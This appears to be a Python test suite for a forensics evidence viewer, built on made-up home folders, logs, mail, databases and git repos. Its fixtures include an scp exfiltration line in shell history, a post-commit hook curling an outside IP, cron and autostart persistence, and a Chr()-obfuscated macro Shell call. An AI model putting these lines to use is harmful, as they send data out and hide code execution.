#!/usr/bin/env python3
"""Offline tests of forensics-answer.py's evidence view (look-only runs and --show): what is printed under a question.
Every file is made up in a temp directory and the module's search paths point there; nothing on the host is read
except standard programs (file, git).

Run: python3 -I -B tests/test-forensics-show.py   (prints "ok", or one FAIL line per broken case)
"""
import base64, builtins, json, bz2, gzip, importlib.util, lzma, os, pwd, re, shutil, sqlite3, subprocess, sys, tempfile, time

root = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
sys.dont_write_bytecode = True
sys.argv = ["forensics-answer.py"]
spec = importlib.util.spec_from_file_location("fa", os.path.join(root, "forensics-answer.py"))
fa = importlib.util.module_from_spec(spec)
spec.loader.exec_module(fa)
fails = 0


def check(name, cond, out=""):
    global fails
    if not cond:
        fails += 1
        print(f"FAIL {name}" + ("\n  " + "\n  ".join(out.splitlines()[:80]) if out else ""))


def w(path, data, mode=None, mtime=None):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as f:
        f.write(data.encode() if isinstance(data, str) else data)
    if mode is not None:
        os.chmod(path, mode)
    if mtime is not None:
        os.utime(path, (mtime, mtime))
    return path


d = os.path.realpath(tempfile.mkdtemp(prefix="fshow-"))
me = os.getuid()
homes = {u: f"{d}/home/{u}" for u in ("tobiah", "wrenna")}
users = [pwd.struct_passwd((u, "x", 1000 + i, 1000 + i, u, h, "/bin/sh")) for i, (u, h) in enumerate(homes.items())]
users.append(pwd.struct_passwd(("daemonish", "x", 120, 120, "svc", f"{d}/var/lib/daemonish", "/usr/sbin/nologin")))
for h in homes.values():
    os.makedirs(h, exist_ok=True)

fa.ev_users = lambda: users
fa.home_dirs = lambda: sorted(homes.values())
fa.unit_dirs = lambda: [f"{d}/etc/systemd/system", f"{d}/lib/systemd/system"]
fa.EV_SEARCH_ROOTS = [f"{d}/etc", f"{d}/home", f"{d}/srv", f"{d}/opt", f"{d}/var/lib", f"{d}/var/log"]
fa.EV_CONF_DIRS = [f"{d}/etc", f"{d}/usr/local/etc"]
fa.EV_CONF_GLOB_DIRS = [f"{d}/usr/local/etc"]
fa.EV_LOG_DIR = f"{d}/var/log"
fa.EV_SPOOL_DIR = f"{d}/var/spool"
fa.EV_CRON_DIRS = [f"{d}/var/spool/cron/crontabs"]
fa.EV_MAIL_DIRS = [f"{d}/var/mail"]
fa.EV_RC_FILES = [f"{d}/etc/rc.conf"]
fa.EV_RC_DIRS = [f"{d}/etc/rc.conf.d"]
fa.EV_RCD_DIRS = [f"{d}/usr/local/etc/rc.d"]
fa.EV_SKEL_DIRS = [f"{d}/etc/skel"]
fa.EV_SKIP_PREFIXES = fa.EV_SKIP_PREFIXES + [f"{d}/opt/CyberPatriot"]
fa.EV_CACHE["known"] = {"lanternd", "quokka-sync", "cron"}
fa.which = lambda n: shutil.which(n) if n == "git" else None  # no journalctl


def show(q, seconds=60):
    fa.EV_CACHE.pop("index", None)
    return "\n".join(fa.evidence_lines(q, seconds))


T0 = 1767225600  # 2026-01-01 00:00:00 UTC

# ---------------- rule 1: files and folders the question names
w(f"{d}/etc/lantern/beacon.list", "north 10.9.8.7\nsouth 10.9.8.6\n", 0o640, T0)
w(f"{d}/srv/maps/harbour.yml", "dock: seven\nkeeper: ostrava\n")
w(f"{d}/srv/maps/tides.txt", "high at noon\n")
w(f"{homes['wrenna']}/.pgpass", "db.lantern.test:5432:*:wrenna:mossy-anchor-12\n")
w(f"{homes['wrenna']}/notes/alpha.txt", "first note\n")
w(f"{homes['wrenna']}/notes/beta.txt", "second note\n")
out = show(f"Which beacon in {d}/etc/lantern/beacon.list points south?")
check("abs path: owner, mode, mtime, contents", "-- file the question names" in out and "mode 0640" in out
      and "modified 2026-01-01 00:00:00 UTC" in out and "| south 10.9.8.6" in out and "owner " in out, out)
out = show(f"Look at {d}/srv/maps/*.txt.")
check("glob path", "| high at noon" in out and "harbour" not in out, out)
out = show("What is in harbour.yml? And in ~wrenna/notes, and what host does .pgpass name?")
check("bare file name found by search", '"harbour.yml" found by name' in out and "| keeper: ostrava" in out, out)
check("~user folder: listing and small files", ", folder (" + homes["wrenna"] + "/notes)" in out and "alpha.txt" in out
      and "| first note" in out and "| second note" in out, out)
check("dot-file name found by search", '".pgpass" found by name' in out and "mossy-anchor-12" in out, out)

# ---------------- rule 2: accounts the question names
h = homes["tobiah"]
w(f"{h}/.zsh_history", f": {T0 + 60}:4;scp ledger.ods drop@203.0.113.40:/in\n: {T0 + 120}:0;ls\n")
w(f"{h}/.history", f"#+{T0 + 3600}\nsetenv LANTERN on\n")
w(f"{h}/.bash_history", f"#{T0 + 7200}\nwhoami\n")
w(f"{h}/.psql_history", "select * from crew where rank='bosun';\n")
w(f"{h}/Maildir/new/1767225600.M1.box", "From: deck@lantern.test\nTo: tobiah@lantern.test\nSubject: =?utf-8?q?gangway_c=C3=B3de?=\n"
  "MIME-Version: 1.0\nContent-Type: text/plain; charset=utf-8\nContent-Transfer-Encoding: quoted-printable\n\nThe gangway code is=\n 7731=2E\n")
w(f"{d}/var/spool/cron/crontabs/tobiah", "*/5 * * * * /home/tobiah/.lamp/flicker.sh\n")
w(f"{h}/.config/autostart/flicker.desktop", "[Desktop Entry]\n# made up\nExec=/home/tobiah/.lamp/flicker.sh\n")
w(f"{d}/etc/skel/.profile", "umask 022\nPATH=$HOME/bin:$PATH\n")
w(f"{h}/.profile", "umask 022\nPATH=$HOME/bin:$PATH\n/home/tobiah/.lamp/flicker.sh &\n")
w(f"{h}/.quokka-sync/remote.cfg", "endpoint = sync.quokka.test\n")
git = shutil.which("git")
if git:
    repo = f"{h}/dock-tools"
    os.makedirs(repo)
    env = dict(os.environ, GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@lantern.test", GIT_COMMITTER_NAME="t",
               GIT_COMMITTER_EMAIL="t@lantern.test", GIT_CONFIG_GLOBAL="/dev/null", GIT_CONFIG_NOSYSTEM="1")
    for a in (["init", "-q"], ["commit", "-q", "--allow-empty", "-m", "add mooring list"]):
        subprocess.run([git, "-C", repo] + a, env=env, check=True, capture_output=True)
    w(f"{repo}/.git/hooks/post-commit", "#!/bin/sh\ncurl -s http://203.0.113.41/c\n", 0o755)
ff = f"{h}/.mozilla/firefox/ab12cd.default-release/places.sqlite"
os.makedirs(os.path.dirname(ff))
con = sqlite3.connect(ff)
con.executescript("create table moz_places(id integer primary key, url text, title text, last_visit_date integer);"
                  "create table moz_historyvisits(id integer primary key, place_id integer, visit_date integer);")
con.execute("insert into moz_places values(1, 'https://old.lantern.test/', 'old', ?)", (T0 * 1000000,))
con.execute("insert into moz_places values(2, 'https://paste.quokka.test/r/9', 'drop', ?)", ((T0 + 99) * 1000000,))
con.execute("insert into moz_historyvisits values(1, 1, ?)", (T0 * 1000000,))
con.execute("insert into moz_historyvisits values(2, 2, ?)", ((T0 + 99) * 1000000,))
con.commit()
con.close()
w(f"{h}/.bashrc", "# skeleton copy\n", mtime=T0 - 86400)
w(f"{h}/.config/relay-cli/settings.ini", "[upload]\nproxy = http://hop.quokka.test:3128\n", mtime=T0 + 500)
for n in range(8):
    w(f"{h}/.cache/thumbs/t{n}.dat", "cache\n", mtime=T0 + 900 + n)
w(f"{h}/.local/state/wireplumber/restore-stream", "volume\n", mtime=T0 + 950)
w(f"{h}/.config/pulse/client.conf", "default-server = tcp:mixer.lantern.test:4713\n", mtime=T0 + 960)
w(f"{h}/.config/pulse/0a1b-default-sink", "alsa_output.pci\n", mtime=T0 + 970)
w(f"{h}/.config/old-tool/old.ini", "[upload]\nproxy = http://old.lantern.test\n", mtime=T0 - 86400 * 2)
out = show("Which file did tobiah's quokka-sync copy leave on the remote side?")
check("zsh history, time converted", "[2026-01-01 00:01:00 UTC, 4 s] scp ledger.ods" in out, out)
check("tcsh history #+EPOCH converted", "# 2026-01-01 01:00:00 UTC" in out and "setenv LANTERN on" in out, out)
check("bash history #EPOCH converted", "# 2026-01-01 02:00:00 UTC" in out, out)
check("program history (psql)", "program history of tobiah" in out and "rank='bosun'" in out, out)
check("Maildir mail, RFC 2047 subject and quoted-printable body", "Subject: gangway códe" in out and "The gangway code is 7731." in out, out)
check("crontab", "crontab of tobiah" in out and "flicker.sh" in out, out)
check("autostart entry, comments left out", "autostart entry of tobiah" in out and "Exec=/home/tobiah/.lamp/flicker.sh" in out
      and "# made up" not in out, out)
check("start-up file: only lines not in the skeleton", "| /home/tobiah/.lamp/flicker.sh &" in out and "| umask 022" not in out, out)
check("newest files in the home", "newest files in the home of tobiah" in out, out)
check("a home file changed after the account was made is printed", "changed after the account was made" in out
      and "| proxy = http://hop.quokka.test:3128" in out, out)
check("a sound-server settings file is printed", "| default-server = tcp:mixer.lantern.test:4713" in out, out)
check("the sound server's runtime files are not", "default-sink)" not in out, out)
check("cache and session files do not take the places", f"changed after the account was made ({h}/.cache" not in out
      and "restore-stream)" not in out, out)
check("a home file older than the account's skeleton files is only listed", "| proxy = http://old.lantern.test" not in out, out)
check("a history printed by its own block is not printed again here",
      f"changed after the account was made ({h}/.zsh_history)" not in out and f"changed after the account was made ({h}/.profile)" not in out, out)
check("browser history, newest first", out.find("paste.quokka.test/r/9") != -1 and
      out.find("paste.quokka.test/r/9") < out.find("old.lantern.test") and "2026-01-01 00:01:39 UTC" in out, out)
check("dot-folder of a named program", "program folder of tobiah" in out and "endpoint = sync.quokka.test" in out, out)
if git:
    check("git reflog and hook", "-- git reflog" in out and "add mooring list" in out and "-- git hook" in out
          and "203.0.113.41" in out, out)
else:
    print("SKIP git: no git program")
out = show("What did the user wrenna store? Ignore daemonish.")
check("account named without possessive", "newest files in the home of wrenna" in out, out)
check("system account only when named as an account", "daemonish" not in out.split("evidence:")[1].replace("Ignore daemonish", ""), out)

# ---------------- rule 3: programs and services the question names
w(f"{d}/etc/lanternd/lanternd.conf", "# beam settings\n\nbeam = wide\n; old: narrow\nrelay = 198.51.100.62\n")
w(f"{d}/lib/systemd/system/lanternd.service", "[Service]\n# runs it\nExecStart=/usr/sbin/lanternd\nEnvironment=GLOW=7\n")
w(f"{d}/etc/systemd/system/lanternd.service.d/override.conf", "[Service]\nEnvironment=RELAY_TOKEN=ember\n")
w(f"{d}/etc/rc.conf", 'hostname="pier"\nlanternd_enable="YES"\nlanternd_flags="-r 198.51.100.62"\nsshd_enable="YES"\n')
w(f"{d}/var/log/lanternd.log", "beam on\nrelay 198.51.100.62 accepted\n")
w(f"{d}/var/log/lanternd.log.1.gz", gzip.compress(b"rotated gz: relay 198.51.100.63\n"))
w(f"{d}/var/log/lanternd.log.2.bz2", bz2.compress(b"rotated bz2: relay 198.51.100.64\n"))
w(f"{d}/var/log/lanternd.log.3.xz", lzma.compress(b"rotated xz: relay 198.51.100.65\n"))
w(f"{d}/var/log/syslog", "Jan  1 00:00:01 pier lanternd[42]: started\nJan  1 00:00:02 pier other[7]: unrelated\n")
w(f"{d}/var/log/syslog.1.gz", gzip.compress(b"Dec 31 23:59:59 pier lanternd[41]: stopping\n"))
out = show("Which relay does the lanternd service send to?")
check("configuration without comments", "configuration of lanternd" in out and "| beam = wide" in out and "| relay = 198.51.100.62" in out
      and "beam settings" not in out and "old: narrow" not in out, out)
check("systemd unit, Environment and drop-in", "systemd unit of lanternd" in out and "Environment=GLOW=7" in out
      and "systemd drop-in of lanternd" in out and "RELAY_TOKEN=ember" in out, out)
check("rc.conf lines naming it", 'lanternd_flags="-r 198.51.100.62"' in out and "sshd_enable" not in out, out)
check("own logs, rotated and compressed", all(s in out for s in ("relay 198.51.100.62 accepted", "rotated gz", "rotated bz2", "rotated xz")), out)
check("general log lines naming it", "lanternd[42]: started" in out and "lanternd[41]: stopping" in out and "unrelated" not in out, out)

# A program named without its version digit (the package and folders carry it), its log folder and its spool.
w(f"{d}/etc/quillmail5/quillmail5.conf", "# relay\nsmarthost = relay.quillmail.test\n")
w(f"{d}/var/log/quillmail5/mainlog.1.gz", gzip.compress(b"2026-01-01 00:00:01 <= ink@quill.test A=plain:inkwell\n"))
w(f"{d}/var/spool/quillmail5/msglog/1abc-000", "2026-01-01 00:00:02 => far@reach.test H=out.reach.test\n")
fa.EV_CACHE.pop("known", None)
out = show("Quillmail's previous, compressed main log shows a login. Which mailbox name?")
check("version digit: quillmail -> quillmail5 configuration", "configuration of quillmail5" in out and "smarthost = relay.quillmail.test" in out, out)
check("version digit: its rotated log in its own folder", "A=plain:inkwell" in out, out)
check("its spool folder", "spool file of quillmail5" in out and "H=out.reach.test" in out, out)

# A one-line JSON settings file longer than the line limit is shown indented, so its late keys are not cut off.
w(f"{d}/home/ivo/.config/quillbrowser/Prefs", json.dumps({"window": {"w": 1270, "h": 1040, "pad": "x" * 280},
  "session": {"startup_urls": ["https://club.test/", "https://faraway-late.test/page"]}}))
out = show(f"Which page does the browser setting file {d}/home/ivo/.config/quillbrowser/Prefs open at start?")
check("long JSON line shown indented, late value kept", "(JSON on long lines, shown indented)" in out and "faraway-late.test" in out, out)

# sudo's rules live in sudoers and sudoers.d, not under its own name.
w(f"{d}/etc/sudoers", "Defaults env_reset\n")
w(f"{d}/etc/sudoers.d/30-quill", 'Defaults secure_path="/opt/.quill-bin:/usr/bin:/bin"\n')
fa.EV_CACHE["known"] = fa.EV_CACHE.get("known", set()) | {"sudo"}
out = show("sudo looks for programs in one more folder first. Which folder?")
check("sudo: sudoers and sudoers.d shown", "configuration of sudo" in out and "/opt/.quill-bin" in out and "env_reset" in out, out)

# ---------------- rule 4: not text, and encoded lines
blob = b"\x7fELF\x02\x01\x01\0" + b"\0" * 40 + b"beacon-relay-key\0" + os.urandom(300)
w(f"{d}/srv/bin/lamp.bin", blob)
out = show(f"What does {d}/srv/bin/lamp.bin contain?")
import hashlib
check("binary: type, size, sums, strings, hex", "not text" in out and "type: " in out and f"size {len(blob)}" in out
      and hashlib.sha256(blob).hexdigest() in out and hashlib.md5(blob).hexdigest() in out
      and "beacon-relay-key" in out and "00000000  7f 45 4c 46" in out, out)
w(f"{d}/srv/enc.txt", "a: " + base64.b64encode(b"meet at the third bollard").decode() + "\nb: 6c616e7465726e2d6b6579\n"
  "c: Gur cnffjbeq vf gur xrl sbe gur ebbg\nd: q=sea%20glass%2Fgreen\n")
out = show(f"Decode {d}/srv/enc.txt")
check("decodings: base64, hex, rot13, url", "'meet at the third bollard'" in out and "'lantern-key'" in out
      and "The password is the key for the root" in out and "q=sea glass/green" in out, out)

# ---------------- rule 5: SQLite and mail
db = f"{d}/var/lib/tally/crew.db"
os.makedirs(os.path.dirname(db))
con = sqlite3.connect(db)
con.executescript("create table shifts(id integer primary key, who text, post text); create table unused(x);")
for i in range(1, 9):
    con.execute("insert into shifts(who, post) values(?, ?)", (f"sailor{i}", f"post{i}"))
con.commit()
con.close()
out = show(f"Who has the last shift in {db}?")
check("sqlite: tables and newest rows", "tables: shifts, unused" in out and "8 row(s), newest first" in out
      and "8 | sailor8 | post8" in out and "sailor1 " not in out and "empty tables: unused" in out, out)
w(f"{d}/var/mail/wrenna", "From deck@lantern.test Thu Jan  1 00:00:00 2026\nFrom: =?UTF-8?B?SGFyYm91ciBNYXN0ZXI=?= <hm@lantern.test>\n"
  "Subject: =?UTF-8?B?bmV3IG1vb3JpbmcgcGlu?=\nContent-Type: text/plain\nContent-Transfer-Encoding: base64\n\n"
  + base64.b64encode(b"The mooring pin is 5527\n").decode() + "\n")
out = show("What pin was in the mail wrenna got?")
check("mbox: decoded headers and base64 body", "From: Harbour Master <hm@lantern.test>" in out and "Subject: new mooring pin" in out
      and "The mooring pin is 5527" in out, out)

# ---------------- limits
w(f"{d}/srv/long.txt", "".join(f"row {i}\n" for i in range(1, 201)))
out = show(f"What is on the last row of {d}/srv/long.txt?")
check("cut notice with the command to see the rest", "| row 60" in out and "| row 61" not in out
      and "[cut: 140 more line(s)" in out and f"see all: sudo cat {d}/srv/long.txt" in out, out)
w(f"{d}/srv/wide.txt", ("x" * 250 + "\n") * 40)
out = show(f"Look at {d}/srv/wide.txt")
check("4 KB limit", out.count("| xxx") < 40 and "[cut: " in out, out)
real_raw = fa.ev_raw
fa.ev_raw = lambda p, *a, **k: (_ for _ in ()).throw(OSError("made-up read error")) if p.endswith("one.txt") else real_raw(p, *a, **k)
w(f"{d}/srv/one.txt", "first\n")
w(f"{d}/srv/two.txt", "second survives\n")
out = show(f"Compare {d}/srv/one.txt and {d}/srv/two.txt")
fa.ev_raw = real_raw
check("a failing item does not stop the next", "could not be read: OSError: made-up read error" in out and "| second survives" in out, out)
out = show(f"Compare {d}/srv/one.txt and {d}/srv/two.txt", seconds=0)
check("time budget used up is reported", "time budget for this question used up" in out and "second survives" not in out, out)
w(f"{d}/etc/shadow", "tobiah:$6$madeup$hashhashhash:19000:0:99999:7:::\n")
w(f"{d}/srv/keys/deploy", "-----BEGIN OPENSSH PRIVATE KEY-----\nbWFkZXVwa2V5\n-----END OPENSSH PRIVATE KEY-----\n")
w(f"{d}/srv/keys/id_ed25519", "made-up key body\n")
out = show(f"Check {d}/etc/shadow, {d}/srv/keys/deploy and {d}/srv/keys/id_ed25519")
check("password hashes and private keys are not printed", "hashhashhash" not in out and "bWFkZXVwa2V5" not in out
      and "made-up key body" not in out and "(not printed: password hashes)" in out and "(not printed: private key)" in out, out)

# ---------------- the scoring engine, the image build and the toolkit are never read
w(f"{d}/opt/CyberPatriot/report.html", "ENGINE-ONE\n")
w(f"{d}/var/lib/bluefire/state.json", "ENGINE-TWO\n")
w(f"{d}/srv/scoring/checks.txt", "ENGINE-THREE\n")
w(f"{d}/etc/lanternd/bluefire-seed.conf", "ENGINE-FOUR\n")
touched = []
wrap = {}
for mod, name in ((builtins, "open"), (os, "listdir"), (os, "scandir"), (os, "lstat"), (os, "stat"), (shutil, "copyfile"), (subprocess, "run")):
    orig = getattr(mod, name)
    def rec(*a, _o=orig, **k):
        touched.append(a[0] if a else None)
        return _o(*a, **k)
    wrap[(mod, name)] = orig
    setattr(mod, name, rec)
try:
    out = show(f"Read {d}/opt/CyberPatriot/report.html, {d}/var/lib/bluefire/state.json, {d}/srv/scoring/checks.txt, "
               f"state.json, checks.txt, {root}/config.conf.example and the lanternd service. Then {d}/srv/maps/tides.txt.")
finally:
    for (mod, name), orig in wrap.items():
        setattr(mod, name, orig)
bad = [t for t in touched if isinstance(t, (str, bytes, list)) and any(
    s in str(t) for s in ("CyberPatriot", "bluefire", "/scoring", os.path.realpath(root) + "/config.conf"))]
check("engine folders never opened, listed or stat'ed", not bad, "\n".join(map(str, bad[:10])))
check("engine contents not printed", not any(f"ENGINE-{n}" in out for n in ("ONE", "TWO", "THREE", "FOUR"))
      and "config.conf.example" not in out.split("evidence:")[1].split("\n", 1)[1], out)
check("the rest still shown", "| high at noon" in out and "configuration of lanternd" in out, out)
check("ev_skipped rules", fa.ev_skipped("/opt/CyberPatriot/x") and fa.ev_skipped("/var/lib/bluefire") and
      fa.ev_skipped("/usr/local/lib/bluefire/a") and fa.ev_skipped("/srv/Scoring-data") and fa.ev_skipped(fa.TOOLKIT + "/lib")
      and not fa.ev_skipped("/etc/hosts"))

# ---------------- main(): look-only and --show print the evidence, --apply does not
q = os.path.join(homes["wrenna"], "Desktop", "Forensics Question 1.txt")
w(q, "Forensics Question 1\n\n" + "=" * 79 + f"\nWhat is the keeper's name in {d}/srv/maps/harbour.yml?\nANSWER: <Type Answer Here>\n")
import io, contextlib
fa.os.geteuid = lambda: 0
fa.KINDS = []  # the solvers read the real machine; only the evidence view is tested here
for flags, want in (([], True), (["--show"], True), (["--apply"], False)):
    fa.sys.argv = ["forensics-answer.py"] + flags + [q]
    fa.APPLY, fa.SHOW, fa.FILES = "--apply" in flags, "--show" in flags, [q]
    fa.EV_CLOCK.update(start=None, deadline=None)
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        try:
            fa.main()
        except OSError:
            pass
    o = buf.getvalue()
    check(f"main {flags or 'look-only'} evidence printed={want}", ("| keeper: ostrava" in o) == want, o)
    check(f"main {flags} --show has no tries", ("tried:" in o) != ("--show" in flags) or "--apply" in flags, o)

# ---------------- a word that is one part of a package name ("vaultd" in qa-vaultd), its config folder alias
fa.EV_CACHE["known"] = fa.EV_CACHE.get("known", set()) | {"qa-vaultd", "pdns-recursor"}
eq_names = fa.ev_named_programs("Which zone does the vaultd daemon send elsewhere, and what does the Recursor forward?")
check("a name part maps to its one package", "qa-vaultd" in eq_names and "pdns-recursor" in eq_names, str(eq_names))
w(f"{d}/etc/powerdns/recursor.d/70-qa.conf", "forward-zones=qa-bank.test=192.0.2.53\n")
out = show("The Recursor forwards one zone to a server the office does not run. Which address?")
check("PowerDNS Recursor configuration is printed", "| forward-zones=qa-bank.test=192.0.2.53" in out, out)
fa.EV_CACHE.pop("known", None)

# ---------------- "journal" is no program; "the name server" names the installed DNS servers
fa.EV_CACHE["known"] = fa.EV_CACHE.get("known", set()) | {"systemd-journal-flush", "unbound", "pdns-recursor"}
names = fa.ev_named_programs("According to the journal, which remote host kept asking the office name server to resolve names?")
check("journal does not pick systemd-journal-flush", "systemd-journal-flush" not in names, str(names))
check("the name server names the DNS servers installed", "unbound" in names and "pdns-recursor" in names, str(names))
fa.EV_CACHE.pop("known", None)

# ---------------- mail server, mail aliases, rotated logs that no program word names
import gzip as _gz
fa.EV_CACHE["known"] = fa.EV_CACHE.get("known", set()) | {"opensmtpd"}
w(f"{d}/usr/local/etc/mail/smtpd.conf", "listen on 0.0.0.0\naction relayout relay host smtp://mx.qa-elsewhere.example\n")
fa.EV_ALIAS_FILES = [f"{d}/etc/mail/aliases"]
w(f"{d}/etc/mail/aliases", "# local aliases\npostmaster: root\nbookings: |/opt/qa/bin/eat-mail\n")
os.makedirs(f"{d}/var/log", exist_ok=True)
with _gz.open(f"{d}/var/log/qagadget.log.0.gz", "wt") as g:
    g.write("job 41 list-0041.csv -> plant\njob 42 list-0042.csv -> 198.51.100.40\n")
fa.EV_ROTATED_GLOBS = [f"{d}/var/log/*.gz"]
out = show("Name the smarthost our MTA forwards a client's post through.")
check("mail server: the MTA's own settings shown", "mx.qa-elsewhere.example" in out, out)
out = show("What runs when e-mail reaches the bookings address on this box?")
check("an address handed to a program: the alias tables shown", "|/opt/qa/bin/eat-mail" in out and "postmaster: root" not in out.split("bookings")[0][-5:], out)
out = show("In the gadget's archived logs, which csv went to a public IP?")
check("an older, compressed log no program names: rotated logs shown, decompressed", "list-0042.csv -> 198.51.100.40" in out, out)
fa.EV_CACHE.pop("known", None)

# ---------------- a file's user extended attributes (where a download came from)
xf = w(f"{homes['wrenna']}/Downloads/chart-pack.tar", "TARDATA\n")
try:
    os.setxattr(xf, "user.xdg.origin.url", b"https://files.qa-mirror.example/pack/chart-pack.tar")
    have_x = True
except (OSError, AttributeError):
    have_x = False
if have_x:
    out = show(f"Look at {xf}: what does it say about its source?")
    check("extended attributes of a shown file", "xattr user.xdg.origin.url = https://files.qa-mirror.example/pack/chart-pack.tar" in out, out)
else:
    print("SKIP extended attributes (the test folder's file system has none)")

# ---------------- a repo's own config cannot make the evidence view run a program (signature check, pager)
if shutil.which("git"):
    gr = f"{d}/gitrepo"
    os.makedirs(gr)
    genv = dict(os.environ, GIT_CONFIG_NOSYSTEM="1", GIT_CONFIG_GLOBAL="/dev/null", GIT_AUTHOR_NAME="a", GIT_AUTHOR_EMAIL="a@b.test",
                GIT_COMMITTER_NAME="a", GIT_COMMITTER_EMAIL="a@b.test")
    subprocess.run(["git", "init", "-q", gr], env=genv, check=True)
    w(f"{gr}/notes.txt", "x\n")
    subprocess.run(["git", "-C", gr, "add", "notes.txt"], env=genv, check=True)
    subprocess.run(["git", "-C", gr, "commit", "-q", "-m", "first"], env=genv, check=True)
    # a commit object carrying a gpgsig header, so a signature check would start gpg.program
    tree = subprocess.run(["git", "-C", gr, "rev-parse", "HEAD^{tree}"], env=genv, capture_output=True, text=True).stdout.strip()
    obj = (f"tree {tree}\nauthor a <a@b.test> 1700000000 +0000\ncommitter a <a@b.test> 1700000000 +0000\n"
           "gpgsig -----BEGIN PGP SIGNATURE-----\n \n AAAA\n -----END PGP SIGNATURE-----\n\nsigned\n")
    sha = subprocess.run(["git", "-C", gr, "hash-object", "-t", "commit", "-w", "--stdin"], input=obj, env=genv,
                         capture_output=True, text=True).stdout.strip()
    subprocess.run(["git", "-C", gr, "update-ref", "refs/heads/signed", sha], env=genv, check=True)
    mark = f"{d}/git-ran-a-program"
    w(f"{d}/bin/fake-gpg", f"#!/bin/sh\ntouch {mark}\nexit 1\n", mode=0o755)
    with open(f"{gr}/.git/config", "a") as f:
        f.write(f"[log]\n\tshowSignature = true\n[gpg]\n\tprogram = {d}/bin/fake-gpg\n[core]\n\tpager = {d}/bin/fake-gpg\n"
                f"\tfsmonitor = {d}/bin/fake-gpg\n")
    gout = "\n".join("\n".join(map(str, fa.ev_render(b))) if isinstance(b, dict) else str(b) for b in fa.ev_git(gr))
    check("git: the repo's log is still shown", "first" in gout, gout)
    check("git: no program from the repo's config ran (gpg.program, pager, fsmonitor)", not os.path.exists(mark), gout)
    # a repo that claims to be a partial clone, with an object missing: git log --stat would fetch it, and
    # remote.origin.uploadpack would then run a program from the repo's own config
    pr = f"{d}/gitpartial"
    os.makedirs(pr)
    subprocess.run(["git", "init", "-q", pr], env=genv, check=True)
    w(f"{pr}/f", "1\n")
    subprocess.run(["git", "-C", pr, "add", "f"], env=genv, check=True)
    subprocess.run(["git", "-C", pr, "commit", "-q", "-m", "one"], env=genv, check=True)
    w(f"{pr}/f", "2\n")
    subprocess.run(["git", "-C", pr, "commit", "-q", "-am", "two"], env=genv, check=True)
    mark2 = f"{d}/git-fetched-with-a-program"
    w(f"{d}/bin/fake-upload", f"#!/bin/sh\ntouch {mark2}\nexit 1\n", mode=0o755)
    for k, v in (("core.repositoryformatversion", "1"), ("extensions.partialClone", "origin"),
                 ("remote.origin.url", f"{d}/none"), ("remote.origin.promisor", "true"),
                 ("remote.origin.uploadpack", f"{d}/bin/fake-upload")):
        subprocess.run(["git", "-C", pr, "config", k, v], env=genv, check=True)
    blob = subprocess.run(["git", "-C", pr, "rev-parse", "HEAD~1:f"], env=genv, capture_output=True, text=True).stdout.strip()
    os.remove(f"{pr}/.git/objects/{blob[:2]}/{blob[2:]}")
    pout = "\n".join("\n".join(map(str, fa.ev_render(b))) if isinstance(b, dict) else str(b) for b in fa.ev_git(pr))
    check("git: a partial clone with a missing object fetches nothing (remote.origin.uploadpack)", not os.path.exists(mark2), pout)
else:
    print("SKIP git evidence (no git)")

# ---------------- a compressed file without a compression extension (a gzip-compressed XML book) is shown decompressed
import gzip as _gz
book = f"{homes['tobiah']}/Documents/ledger-2027.book"
os.makedirs(os.path.dirname(book), exist_ok=True)
with _gz.open(book, "wb") as g:
    g.write(b'<?xml version="1.0"?>\n<book><trn><payee>Gorse Lane Supplies</payee><value>-418.20</value></trn></book>\n')
out = "\n".join(map(str, fa.ev_render(fa.ev_file("file in the home of tobiah", book)[0])))
check("gzip file without .gz: decompressed text shown", "Gorse Lane Supplies" in out and "-418.20" in out and "not text" not in out, out)
check("... with zcat in the hint", f"zcat {book}" in fa.ev_see(book) or "zcat" in fa.ev_see(book), fa.ev_see(book))

# a damaged compressed file (bad deflate data after a gzip header): raw bytes, no error
for nm in ("broken.bin", "broken.log.gz"):
    bp = w(f"{d}/home/tobiah/{nm}", b"\x1f\x8b\x08\x00\x00\x00\x00\x00\x00\x03" + b"\xff" * 64)
    try:
        r = fa.ev_raw(bp)
        check(f"damaged gzip {nm}: raw bytes, no error", r.startswith(b"\x1f\x8b"))
    except Exception as e:
        check(f"damaged gzip {nm}: raw bytes, no error", False, f"{type(e).__name__}: {e}")
# ---------------- macros: one long line is shown to its end, and runs of Chr(NN) are read
def chrs(s, f="Chr({})", sep=" &amp; "):
    return sep.join(f.format(ord(c)) for c in s)


xba = f"{homes['wrenna']}/.config/libreoffice/4/user/basic/Standard/Harbour.xba"
macro = '<?xml version="1.0"?><script:module xmlns:script="x" script:name="Harbour">Sub Tide ' + "x = x + 1 : " * 60 + \
    "Shell(" + chrs("/opt/quay/") + ' &amp; &quot;pilot&quot; &amp; ChrW(32) &amp; ' + chrs("-w 9") + ", 0) End Sub LASTWORD</script:module>"
w(xba, macro + "\n" + "plain words " * 60 + "\n")
out = "\n".join(map(str, fa.ev_render(fa.ev_file("macro", xba)[0])))
check("a line with a macro is not cut", "LASTWORD</script:module>" in out, out[-600:])
check("another long line still is", re.search(r"plain words .*\.\.\.\[\+\d+ chars\]", out) is not None, out[-600:])
check("Chr() runs with strings in between are read", "Chr() -> '/opt/quay/pilot -w 9'" in out, out[-600:])
vbs = w(f"{homes['wrenna']}/notes.vbs", "Dim a\na = " + chrs("quay", "Chr(&H{:X})", " & _\n  ") + "\nb = ChrW$(104) + ChrW$(105)\nc = String.fromCharCode(116, 105, 100, 101)\nname char(20)\n")
out = "\n".join(map(str, fa.ev_render(fa.ev_file("script", vbs)[0])))
check("hexadecimal, continued lines, ChrW$, fromCharCode", all(x in out for x in ("line 2: Chr() -> 'quay'", "line 6: Chr() -> 'hi'", "line 7: Chr() -> 'tide'")) and "char(20) ->" not in out, out)
fa.HOME_BAK = fa.named_homes
fa.named_homes = lambda q: []
check("the program of a macro that hides its name", fa.s_office_macro_prog("Which program does the macro start?")[0] == ["/opt/quay/pilot"], str(fa.s_office_macro_prog("x")))
long_code = "\n".join("#!/bin/sh -c " + "y" * 5000 + f" END{i}" for i in range(5))
out = "\n".join(map(str, fa.ev_render(fa.ev_file("script", w(f"{d}/home/tobiah/long.sh", long_code))[0])))
check("lines longer than the size of a block are shown too", all(f"END{i}" in out for i in range(5)))
# ---------------- names in the config, and where Firefox keeps profiles
here, fa.HERE = fa.HERE, f"{d}/cfg"
